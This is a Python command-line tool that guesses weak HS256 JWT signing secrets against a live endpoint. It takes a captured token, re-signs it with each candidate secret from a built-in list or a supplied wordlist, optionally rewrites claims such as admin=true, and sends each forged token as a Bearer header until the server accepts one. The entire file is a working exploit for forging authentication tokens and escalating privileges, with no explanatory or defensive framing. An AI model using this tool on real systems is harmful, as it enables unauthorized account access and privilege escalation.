import argparse
import base64
import hashlib
import hmac
import json
import sys
import urllib.error
import urllib.request


DEFAULT_CANDIDATES = [
    "random",
    "secret",
    "changeme",
    "password",
    "password123",
    "admin",
    "jwt",
    "jwtsecret",
    "token",
    "dev",
    "test",
    "staging",
    "prod",
    "demo",
]


def b64url_decode(value: str) -> bytes:
    padding = "=" * (-len(value) % 4)
    return base64.urlsafe_b64decode(value + padding)


def b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def parse_token(token: str) -> tuple[dict, dict]:
    header_b64, payload_b64, _sig_b64 = token.split(".")
    header = json.loads(b64url_decode(header_b64))
    payload = json.loads(b64url_decode(payload_b64))
    return header, payload


def sign_hs256(header: dict, payload: dict, secret: str) -> str:
    header_b64 = b64url_encode(json.dumps(header, separators=(",", ":"), sort_keys=True).encode("utf-8"))
    payload_b64 = b64url_encode(json.dumps(payload, separators=(",", ":"), sort_keys=True).encode("utf-8"))
    signing_input = f"{header_b64}.{payload_b64}".encode("ascii")
    signature = hmac.new(secret.encode("utf-8"), signing_input, hashlib.sha256).digest()
    return f"{header_b64}.{payload_b64}.{b64url_encode(signature)}"


def parse_headers(values: list[str]) -> dict[str, str]:
    headers: dict[str, str] = {}
    for value in values:
        key, sep, header_value = value.partition(":")
        if not sep:
            raise ValueError(f"Invalid header: {value}")
        headers[key.strip()] = header_value.strip()
    return headers


def parse_claim_updates(values: list[str]) -> dict[str, object]:
    updates: dict[str, object] = {}
    for value in values:
        key, sep, raw = value.partition("=")
        if not sep:
            raise ValueError(f"Invalid claim update: {value}")
        raw = raw.strip()
        if raw.lower() in {"true", "false"}:
            updates[key.strip()] = raw.lower() == "true"
            continue
        try:
            updates[key.strip()] = int(raw)
            continue
        except ValueError:
            pass
        updates[key.strip()] = raw
    return updates


def request_once(url: str, method: str, body: str | None, headers: dict[str, str], timeout: int) -> tuple[int, str]:
    data = body.encode("utf-8") if body is not None else None
    request = urllib.request.Request(url=url, data=data, method=method.upper(), headers=headers)
    try:
        with urllib.request.urlopen(request, timeout=timeout) as response:
            return response.status, response.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", errors="replace")


def main() -> int:
    parser = argparse.ArgumentParser(description="Try a short HS256 JWT secret candidate set against a live endpoint.")
    parser.add_argument("--token", required=True, help="Captured JWT")
    parser.add_argument("--url", required=True, help="Validation URL, e.g. http://127.0.0.1:5000/me")
    parser.add_argument("--method", default="GET", help="HTTP method for validation request")
    parser.add_argument("--body", default=None, help="Optional request body")
    parser.add_argument("--header", action="append", default=[], help="Extra header, e.g. Content-Type: application/json")
    parser.add_argument("--candidate", action="append", default=[], help="Extra candidate secret")
    parser.add_argument("--wordlist-file", default=None, help="Optional newline-delimited candidate file")
    parser.add_argument("--set", action="append", default=[], help="Optional claim override, e.g. admin=true")
    parser.add_argument("--expect-status", type=int, default=200, help="Status code treated as acceptance")
    parser.add_argument("--timeout", type=int, default=10, help="HTTP timeout in seconds")
    args = parser.parse_args()

    header, payload = parse_token(args.token)
    if header.get("alg") != "HS256":
        print(json.dumps({"ok": False, "reason": f"Unsupported alg {header.get('alg')}"}))
        return 1

    candidates = list(dict.fromkeys(DEFAULT_CANDIDATES + args.candidate))
    if args.wordlist_file:
        with open(args.wordlist_file, "r", encoding="utf-8") as handle:
            candidates.extend(line.strip() for line in handle if line.strip())
        candidates = list(dict.fromkeys(candidates))

    claim_updates = parse_claim_updates(args.set)
    headers = parse_headers(args.header)

    for candidate in candidates:
        forged_payload = dict(payload)
        forged_payload.update(claim_updates)
        forged_token = sign_hs256(header, forged_payload, candidate)
        request_headers = dict(headers)
        request_headers["Authorization"] = f"Bearer {forged_token}"
        status, body = request_once(args.url, args.method, args.body, request_headers, args.timeout)
        if status == args.expect_status:
            print(
                json.dumps(
                    {
                        "ok": True,
                        "candidate": candidate,
                        "status": status,
                        "claims": forged_payload,
                        "body_excerpt": body[:500],
                    }
                )
            )
            return 0

    print(json.dumps({"ok": False, "tried": candidates}))
    return 2


if __name__ == "__main__":
    sys.exit(main())
